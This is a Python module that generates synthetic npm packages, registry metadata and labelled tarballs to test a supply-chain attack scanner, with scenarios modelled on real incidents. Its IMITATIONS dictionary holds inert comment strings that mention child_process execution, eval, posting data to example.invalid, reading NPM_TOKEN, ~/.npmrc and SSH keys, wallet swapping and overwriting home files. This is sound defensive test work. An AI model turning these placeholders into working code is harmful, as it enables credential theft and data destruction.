# Synthetic npm packages that imitate known attack patterns.
#
# Nothing in here is malware. Each "malicious" version only contains
# comments that mention the things real attacks do (child_process, eval,
# reading tokens, and so on), so the scanner's patterns match, but there is
# no working code behind them.
#
# Everything is built in memory: the registry data and the tarballs are
# generated on demand and are never written to disk. That means nothing is
# downloaded and antivirus has nothing to react to.
#
# The scenarios are modelled on real incidents:
#   account_takeover      a maintainer's account is phished (chalk, 2025)
#   hijacked_install      hijacked account adds an install script (ua-parser-js, 2021)
#   malicious_dependency  new maintainer adds a bad dependency (event-stream, 2018)
#   typosquat             brand-new look-alike package from a new account
#   maintainer_sabotage   the real maintainer ships harmful code (node-ipc, 2022)
# The benign packages include legitimate versions of the same signals
# (install scripts, a maintainer handover, quick hotfixes), so the two
# groups cannot be told apart by one column alone.
import base64
import functools
import gzip
import hashlib
import io
import json
import tarfile
from datetime import datetime, timedelta, timezone

import pandas as pd

# Synthetic tarballs use this made-up address instead of the npm registry.
URL_PREFIX = "synthetic://registry/"

BANNER = "// SYNTHETIC TEST FIXTURE. Inert text only: it does nothing if run.\n"

# Text that imitates what a malicious file mentions. It is only ever put
# inside a comment block.
IMITATIONS = {
    "child_process": "require('child_process').exec(<command placeholder>)",
    "eval":          "eval(<decoded payload placeholder>)",
    "network":       "require('https').request('https://example.invalid/collect')",
    "env":           "process.env.NPM_TOKEN, ~/.npmrc, ~/.ssh/id_rsa",
    "wallet":        "swap address read from wallet.dat or MetaMask",
    "overwrite":     "fs.writeFile(<every file in the home folder>, <message>)",
}

# Harmless code for packages that use these features for normal reasons.
LEGIT_BUILD_JS = (
    BANNER
    + "const { execFile } = require('child_process');\n"
    + "module.exports = function build(done) { execFile('node-gyp', ['rebuild'], done); };\n"
)
LEGIT_HTTP_JS = (
    BANNER
    + "const https = require('https');\n"
    + "const proxy = process.env.HTTPS_PROXY;\n"
    + "module.exports = function get(url, done) { https.get(url, { proxy }, done); };\n"
)


# The harmless index.js of an ordinary synthetic version.
#
# It mentions nothing the scanner looks for, so benign versions get
# no scan flags unless a file is added on purpose.
def benign_js(name, version):
    return BANNER + f"module.exports = function () {{ return '{name} {version}'; }};\n"


# A file that looks suspicious to the scanner but is only comments.
def imitation_js(*kinds):
    lines = [BANNER, "module.exports = function () {};", "/* Imitation of a malicious payload:"]
    lines += ["   " + IMITATIONS[kind] for kind in kinds]
    lines.append("*/")
    return "\n".join(lines) + "\n"


# A publish time in UTC.
#
# Fixed dates (not "now") keep the synthetic dataset identical on
# every run.
def when(year, month, day, hour=10):
    return datetime(year, month, day, hour, tzinfo=timezone.utc)


# One version of a synthetic package.
def release(name, version, published, publisher, maintainers, deps=None,
            scripts=None, files=None, git_head=True, attested=False,
            label="benign", scenario="benign"):
    all_files = {"index.js": benign_js(name, version)}
    all_files.update(files or {})
    return {
        "version": version, "published": published, "publisher": publisher,
        "maintainers": maintainers, "deps": deps or {}, "scripts": scripts or {},
        "files": all_files, "git_head": git_head, "attested": attested,
        "label": label, "scenario": scenario,
    }


# A series of ordinary releases, spaced a little unevenly.
def benign_run(name, versions, start, gap_days, publisher, maintainers, **options):
    releases = []
    published = start
    for i, version in enumerate(versions):
        releases.append(release(name, version, published, publisher, maintainers, **options))
        published += timedelta(days=gap_days + (i * 7) % 11, hours=(i * 5) % 9)
    return releases


# Return {package name: {"repository": url or None, "releases": [...]}}.
def _build_packages():
    packages = {}

    # --- account_takeover: a co-maintainer's account is phished ------------
    name = "synth-colorize"
    team = ["synth-alice", "synth-bob"]
    rel = benign_run(name, ["2.0.0", "2.1.0", "2.2.0", "3.0.0", "3.1.0", "3.2.0", "3.3.0", "3.4.0"],
                     when(2024, 1, 10), 45, "synth-alice", team, attested=True)
    last = rel[-1]["published"]
    rel.append(release(name, "3.4.1", last + timedelta(days=22, hours=3), "synth-bob", team,
                       files={"lib/hook.js": imitation_js("network", "wallet", "eval")},
                       git_head=False, label="malicious", scenario="account_takeover"))
    rel.append(release(name, "3.4.2", last + timedelta(days=22, hours=5), "synth-alice", team, attested=True))
    rel.append(release(name, "3.5.0", last + timedelta(days=70), "synth-alice", team, attested=True))
    packages[name] = {"repository": True, "releases": rel}

    # --- hijacked_install: three bad versions in one minute ----------------
    name = "synth-ua-detect"
    team = ["synth-carol"]
    rel = benign_run(name, ["0.7.26", "0.7.27", "0.7.28", "0.7.29", "0.8.0", "1.0.0"],
                     when(2024, 3, 5), 30, "synth-carol", team)
    attack = rel[-1]["published"] + timedelta(days=60)
    bad = {
        "scripts": {"preinstall": "node preinstall.js"},
        "files": {"preinstall.js": imitation_js("child_process", "network", "env")},
        "git_head": False, "label": "malicious", "scenario": "hijacked_install",
    }
    rel.append(release(name, "0.7.30", attack, "synth-carol", team, **bad))
    rel.append(release(name, "0.8.1", attack + timedelta(seconds=45), "synth-carol", team, **bad))
    rel.append(release(name, "1.0.1", attack + timedelta(seconds=80), "synth-carol", team, **bad))
    fix = attack + timedelta(hours=4)
    rel.append(release(name, "0.7.31", fix, "synth-carol", team))
    rel.append(release(name, "0.8.2", fix + timedelta(minutes=3), "synth-carol", team))
    rel.append(release(name, "1.0.2", fix + timedelta(minutes=6), "synth-carol", team))
    packages[name] = {"repository": True, "releases": rel}

    # --- malicious_dependency: new maintainer adds a bad dependency --------
    name = "synth-stream-utils"
    deps = {"synth-through": "^2.3.0"}
    rel = benign_run(name, ["3.3.0", "3.3.1", "3.3.2", "3.3.3", "3.3.4"],
                     when(2024, 2, 1), 60, "synth-dave", ["synth-dave"], deps=deps)
    handover = rel[-1]["published"] + timedelta(days=75)
    team = ["synth-dave", "synth-erin"]
    rel.append(release(name, "3.3.5", handover, "synth-erin", team, deps=deps))
    rel.append(release(name, "3.3.6", handover + timedelta(days=4), "synth-erin", team,
                       deps={**deps, "synth-flatmap": "^0.1.0"},
                       label="malicious", scenario="malicious_dependency"))
    rel.append(release(name, "4.0.0", handover + timedelta(days=15), "synth-erin", team, deps=deps))
    packages[name] = {"repository": True, "releases": rel}

    # The dependency itself: clean first version, payload in the second.
    name = "synth-flatmap"
    rel = [
        release(name, "0.1.0", handover - timedelta(days=5), "synth-erin", ["synth-erin"], git_head=False),
        release(name, "0.1.1", handover + timedelta(days=3), "synth-erin", ["synth-erin"],
                files={"index.min.js": imitation_js("eval", "env")},
                git_head=False, label="malicious", scenario="malicious_dependency"),
    ]
    packages[name] = {"repository": False, "releases": rel}

    # --- typosquat: new look-alike package from a new account --------------
    name = "synth-expresss-helper"
    bad = {
        "scripts": {"postinstall": "node setup.js"},
        "files": {"setup.js": imitation_js("child_process", "env", "network")},
        "git_head": False, "label": "malicious", "scenario": "typosquat",
    }
    rel = [
        release(name, "1.0.0", when(2026, 6, 2), "synth-newacct-4821", ["synth-newacct-4821"], **bad),
        release(name, "1.0.1", when(2026, 6, 2, 13), "synth-newacct-4821", ["synth-newacct-4821"], **bad),
    ]
    packages[name] = {"repository": False, "releases": rel}

    # --- maintainer_sabotage: the real maintainer ships harmful code -------
    name = "synth-ipc-bus"
    team = ["synth-frank"]
    rel = benign_run(name, ["9.1.0", "9.1.1", "9.2.0", "9.2.1", "10.0.0", "10.0.1", "10.1.0"],
                     when(2024, 4, 12), 50, "synth-frank", team)
    attack = rel[-1]["published"] + timedelta(days=35)
    bad = {
        "files": {"dao/geo.js": imitation_js("network", "overwrite")},
        "label": "malicious", "scenario": "maintainer_sabotage",
    }
    rel.append(release(name, "10.1.1", attack, "synth-frank", team, **bad))
    rel.append(release(name, "10.1.2", attack + timedelta(hours=10), "synth-frank", team, **bad))
    rel.append(release(name, "10.1.3", attack + timedelta(days=9), "synth-frank", team))
    packages[name] = {"repository": True, "releases": rel}

    # --- benign: install script and child_process for a normal reason ------
    name = "synth-native-build"
    rel = benign_run(name, ["1.0.0", "1.1.0", "1.2.0", "1.2.1", "1.3.0", "1.4.0", "1.4.1", "1.5.0"],
                     when(2024, 5, 20), 55, "synth-grace", ["synth-grace"],
                     scripts={"install": "node-gyp rebuild"},
                     files={"build.js": LEGIT_BUILD_JS})
    packages[name] = {"repository": True, "releases": rel}

    # --- benign: network use, a real handover, a hotfix, a new dependency --
    name = "synth-http-kit"
    http = {"files": {"lib/request.js": LEGIT_HTTP_JS}, "attested": True}
    rel = benign_run(name, ["4.0.0", "4.1.0", "4.2.0"], when(2024, 6, 3), 70,
                     "synth-heidi", ["synth-heidi"], **http)
    handover = rel[-1]["published"] + timedelta(days=80)
    team = ["synth-heidi", "synth-ivan"]
    rel.append(release(name, "4.3.0", handover, "synth-ivan", team, **http))
    rel.append(release(name, "4.3.1", handover + timedelta(hours=2), "synth-ivan", team, **http))
    rel.append(release(name, "4.4.0", handover + timedelta(days=64), "synth-ivan", team,
                       deps={"synth-retry": "^1.0.0"}, **http))
    rel.append(release(name, "4.5.0", handover + timedelta(days=140), "synth-ivan", team,
                       deps={"synth-retry": "^1.0.0"}, **http))
    rel.append(release(name, "4.6.0", handover + timedelta(days=215), "synth-heidi", team,
                       deps={"synth-retry": "^1.0.0"}, **http))
    packages[name] = {"repository": True, "releases": rel}

    # --- benign: a plain small package -------------------------------------
    name = "synth-tiny-util"
    rel = benign_run(name, ["0.1.0", "0.2.0", "0.2.1", "1.0.0", "1.0.1", "1.1.0"],
                     when(2024, 7, 15), 90, "synth-judy", ["synth-judy"])
    packages[name] = {"repository": True, "releases": rel}

    return packages


# Write a time the way the npm registry does, so the collector
# reads synthetic and real data with the same code.
def _iso(moment):
    return moment.strftime("%Y-%m-%dT%H:%M:%S.000Z")


# The made-up address of a synthetic tarball.
#
# It starts with synthetic:// so the scanner can never mistake it
# for something to download.
def _tarball_url(name, version):
    return f"{URL_PREFIX}{name}/-/{name}-{version}.tgz"


# Build the .tgz bytes for one version, in memory.
#
# Timestamps are fixed at zero so the same input always gives exactly
# the same bytes, and therefore the same hashes.
def _build_tarball(name, rel):
    package_json = json.dumps(
        {"name": name, "version": rel["version"], "scripts": rel["scripts"],
         "dependencies": rel["deps"]},
        indent=2,
    )
    files = {"package.json": package_json, **rel["files"]}

    buffer = io.BytesIO()
    with gzip.GzipFile(fileobj=buffer, mode="wb", mtime=0) as gz:
        with tarfile.open(fileobj=gz, mode="w") as tar:
            for path, text in files.items():
                content = text.encode("utf-8")
                info = tarfile.TarInfo(f"package/{path}")
                info.size = len(content)
                tar.addfile(info, io.BytesIO(content))
    return buffer.getvalue()


# Build everything once: registry documents, tarballs and labels.
@functools.lru_cache(maxsize=None)
def _dataset():
    documents, tarballs, labels = {}, {}, {}

    for name, package in _build_packages().items():
        releases = package["releases"]
        versions, times = {}, {}
        for rel in releases:
            version = rel["version"]
            url = _tarball_url(name, version)
            data = _build_tarball(name, rel)
            tarballs[url] = data

            meta = {
                "name": name,
                "version": version,
                "scripts": rel["scripts"],
                "dependencies": rel["deps"],
                "_npmUser": {"name": rel["publisher"]},
                "maintainers": [{"name": m} for m in rel["maintainers"]],
                "dist": {
                    "tarball": url,
                    "shasum": hashlib.sha1(data).hexdigest(),
                    "integrity": "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode(),
                    # The registry signs every upload, good or bad.
                    "signatures": [{"keyid": "SYNTHETIC", "sig": "synthetic"}],
                },
            }
            if package["repository"]:
                meta["repository"] = {"type": "git", "url": f"synthetic://git/{name}.git"}
            if rel["git_head"]:
                meta["gitHead"] = hashlib.sha1(f"{name}@{version}".encode()).hexdigest()
            if rel["attested"]:
                meta["dist"]["attestations"] = {
                    "url": f"synthetic://attestations/{name}@{version}",
                    "provenance": {"predicateType": "https://slsa.dev/provenance/v1"},
                }

            versions[version] = meta
            times[version] = _iso(rel["published"])
            labels[(name, version)] = (rel["label"], f"synthetic:{rel['scenario']}")

        first = _iso(min(rel["published"] for rel in releases))
        latest = max(releases, key=lambda rel: rel["published"])
        documents[name] = {
            "name": name,
            "dist-tags": {"latest": latest["version"]},
            "time": {"created": first, "modified": _iso(latest["published"]), **times},
            "versions": versions,
        }

    return documents, tarballs, labels


# --- What the collector uses ------------------------------------------------

# The names of all synthetic packages, for main.py to collect.
def package_names():
    return tuple(_dataset()[0])


# True if a package is one of the synthetic ones.
#
# The collector asks this before every network step, so synthetic
# packages never trigger a download or a lookup.
def is_synthetic(name):
    return name in _dataset()[0]


# Same shape as the document the npm registry returns for a package.
def load_package(name):
    return _dataset()[0][name]


# Return the tarball bytes for a synthetic url, or None.
def get_tarball(url):
    return _dataset()[1].get(url)


# Return {version: (label, label_source)} for one synthetic package.
def get_labels(name):
    return {
        version: label
        for (package, version), label in _dataset()[2].items()
        if package == name
    }


# Made-up GitHub profiles for the synthetic publishers, with the same
# columns that collect_publishers() returns for real ones.
_PROFILES = [
    # publisher,          found, real name,        repos, followers, account created
    ("synth-alice",        True,  "Synthetic Alice", 140, 3100, "2012-04-11T09:00:00Z"),
    ("synth-bob",          True,  "Synthetic Bob",    60,  420, "2014-08-30T09:00:00Z"),
    ("synth-carol",        True,  "Synthetic Carol",  85, 1900, "2011-02-17T09:00:00Z"),
    ("synth-dave",         True,  "Synthetic Dave",  300, 5200, "2010-06-05T09:00:00Z"),
    # Account made a few weeks before it started publishing.
    ("synth-erin",         True,  None,                2,    0, "2024-12-01T09:00:00Z"),
    # npm name with no matching GitHub account.
    ("synth-newacct-4821", False, None,             None, None, None),
    ("synth-frank",        True,  "Synthetic Frank",  95,  800, "2013-11-23T09:00:00Z"),
    ("synth-grace",        True,  "Synthetic Grace",  40,  150, "2016-01-09T09:00:00Z"),
    ("synth-heidi",        True,  "Synthetic Heidi", 120, 2400, "2012-10-02T09:00:00Z"),
    ("synth-ivan",         True,  "Synthetic Ivan",   70,  610, "2015-03-14T09:00:00Z"),
    ("synth-judy",         True,  "Synthetic Judy",   25,   90, "2017-07-28T09:00:00Z"),
]


# Stand-in for the GitHub lookup. No request is made.
def collect_publishers(df):
    profiles = pd.DataFrame([
        {
            "publisher":       publisher,
            "found_on_github": found,
            "github_url":      None,
            "real_name":       real_name,
            "company":         None,
            "location":        None,
            "public_repos":    repos,
            "followers":       followers,
            "github_created":  created,
        }
        for publisher, found, real_name, repos, followers, created in _PROFILES
    ])
    packages_per_publisher = (
        df.groupby("publisher")["package"]
        .nunique()
        .rename("n_packages")
        .reset_index()
    )
    return profiles.merge(packages_per_publisher, on="publisher", how="left")
